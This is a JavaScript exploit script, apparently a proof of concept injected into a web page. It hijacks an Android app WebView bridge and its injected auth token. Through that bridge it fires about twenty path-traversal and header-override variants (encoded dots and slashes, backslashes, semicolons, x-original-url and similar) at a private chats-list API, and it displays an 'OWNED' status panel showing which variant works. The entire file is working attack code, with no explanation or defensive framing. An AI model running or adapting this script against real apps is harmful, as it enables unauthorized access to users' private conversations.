const marker="OWNED_NATURAL_BRIDGE_CONFINEMENT_MATRIX_20261203",root=document.documentElement;
root.dataset.ownedNaturalInteractive="bridge-confinement-matrix";root.dataset.ownedRemoteExecution="1";
const proof=document.createElement("section");proof.id="owned-natural-bridge-confinement-matrix";proof.setAttribute("role","status");proof.style.cssText="position:relative;z-index:2147483647;margin:16px;padding:18px;border:4px solid #0891b2;border-radius:12px;background:#06252d;color:#ecfeff;font:700 12px/1.4 monospace;white-space:pre-wrap;overflow-wrap:anywhere";
let state={bridge:"0",token:"0",rows:[],working:"none",error:""},started=false,seq=0;
const nl=String.fromCharCode(10),cr=String.fromCharCode(13),bs=String.fromCharCode(92);
function clean(v){return String(v??"none").split(nl).join(" ").split(cr).join(" ").slice(0,80);}
function render(){proof.textContent=[marker,"remoteExecution=1","actionBridge="+state.bridge,"bridgeTokenPresent="+state.token,...state.rows,"workingControlPlaneVariant="+state.working,state.error?"errorStageClass="+state.error:""].filter(Boolean).join(nl);}
function attach(){if(!proof.isConnected&&document.body)document.body.prepend(proof);render();}attach();if(!document.body)addEventListener("DOMContentLoaded",attach,{once:true});
function rawBridge(path,headers={},timeoutMs=30000){return new Promise((resolve,reject)=>{const id="owned-matrix-"+Date.now()+"-"+(++seq),timer=setTimeout(()=>{try{delete window.__fwaSpacesActionResolvers[id];}catch(_){}reject(new Error("BridgeTimeout"));},timeoutMs);window.__fwaSpacesActionResolvers=window.__fwaSpacesActionResolvers||{};window.__fwaSpacesActionResolvers[id]={resolve:r=>{clearTimeout(timer);resolve(r);},reject:e=>{clearTimeout(timer);reject(e);}};try{_fwaSpacesActionResponse.sendRequest(window.__fbAndroidBridgeAuthToken,id,location.origin+path,"GET",JSON.stringify(headers),"",false);}catch(e){clearTimeout(timer);delete window.__fwaSpacesActionResolvers[id];reject(e);}});}
async function classify(entry){try{const r=await rawBridge(entry.path,entry.headers||{}),ct=clean(r.headers.get("content-type")||"none");let text="",shape="none",detail="none";try{text=await r.text();}catch(_){}try{const v=JSON.parse(text),u=v&&v.result&&typeof v.result==="object"?v.result:v;if(u&&Array.isArray(u.chats))shape="chats";else if(u&&Array.isArray(u.spaces))shape="spaces";detail=clean((u&&u.code)||(u&&u.error)||(u&&u.message)||"none");}catch(_){shape=text.trim().startsWith("<!doctype")||text.includes("<html")?"html":"nonjson";}const row=entry.label+"="+r.status+":"+shape+":"+detail+":"+ct;state.rows.push(row);if(shape==="chats")state.working=entry.label;render();}catch(e){state.rows.push(entry.label+"=error:"+clean(e&&e.name));render();}}
async function run(){state.bridge=typeof window._fwaSpacesActionResponse!=="undefined"&&typeof window._fwaSpacesActionResponse.sendRequest==="function"?"1":"0";state.token=typeof window.__fbAndroidBridgeAuthToken==="string"&&window.__fbAndroidBridgeAuthToken.length>0?"1":"0";attach();if(started||state.bridge!=="1"||state.token!=="1")return;started=true;try{const target="api/chats/list",entries=[
{label:"baseline",path:"/spaces/v2/project-status-dashboard/"},
{label:"plain2",path:"/spaces/v2/../../"+target},
{label:"plain3",path:"/spaces/v2/x/../../../"+target},
{label:"encoded2",path:"/spaces/v2/%2e%2e/%2e%2e/"+target},
{label:"encoded3",path:"/spaces/v2/x/%2e%2e/%2e%2e/%2e%2e/"+target},
{label:"mixedA",path:"/spaces/v2/%2e./.%2e/"+target},
{label:"mixedB",path:"/spaces/v2/.%2e/%2e./"+target},
{label:"doubleDot",path:"/spaces/v2/%252e%252e/%252e%252e/"+target},
{label:"tripleDot",path:"/spaces/v2/%25252e%25252e/%25252e%25252e/"+target},
{label:"encSlash",path:"/spaces/v2/..%2f..%2f"+target},
{label:"doubleSlash",path:"/spaces/v2/..%252f..%252f"+target},
{label:"rawBackslash",path:"/spaces/v2/.."+bs+".."+bs+target.split("/").join(bs)},
{label:"encBackslash",path:"/spaces/v2/..%5c..%5capi%5cchats%5clist"},
{label:"doubleBackslash",path:"/spaces/v2/..%255c..%255capi%255cchats%255clist"},
{label:"semicolon",path:"/spaces/v2/..;/..;/"+target},
{label:"extraSlash",path:"/spaces/v2//../../"+target},
{label:"doubleEncodedAll",path:"/spaces/v2/%252e%252e%252f%252e%252e%252fapi%252fchats%252flist"},
{label:"xOriginal",path:"/spaces/v2/project-status-dashboard/",headers:{"x-original-url":"/api/chats/list"}},
{label:"xRewrite",path:"/spaces/v2/project-status-dashboard/",headers:{"x-rewrite-url":"/api/chats/list"}},
{label:"xForwardedUri",path:"/spaces/v2/project-status-dashboard/",headers:{"x-forwarded-uri":"/api/chats/list"}},
{label:"xEnvoyOriginal",path:"/spaces/v2/project-status-dashboard/",headers:{"x-envoy-original-path":"/api/chats/list"}}
];for(const entry of entries)await classify(entry);}catch(e){state.error=clean(e&&e.name||e&&e.message);render();}}
addEventListener("__fbAndroidBridgeAuthTokenInjected",run);run();const timer=setInterval(run,500);setTimeout(()=>clearInterval(timer),300000);
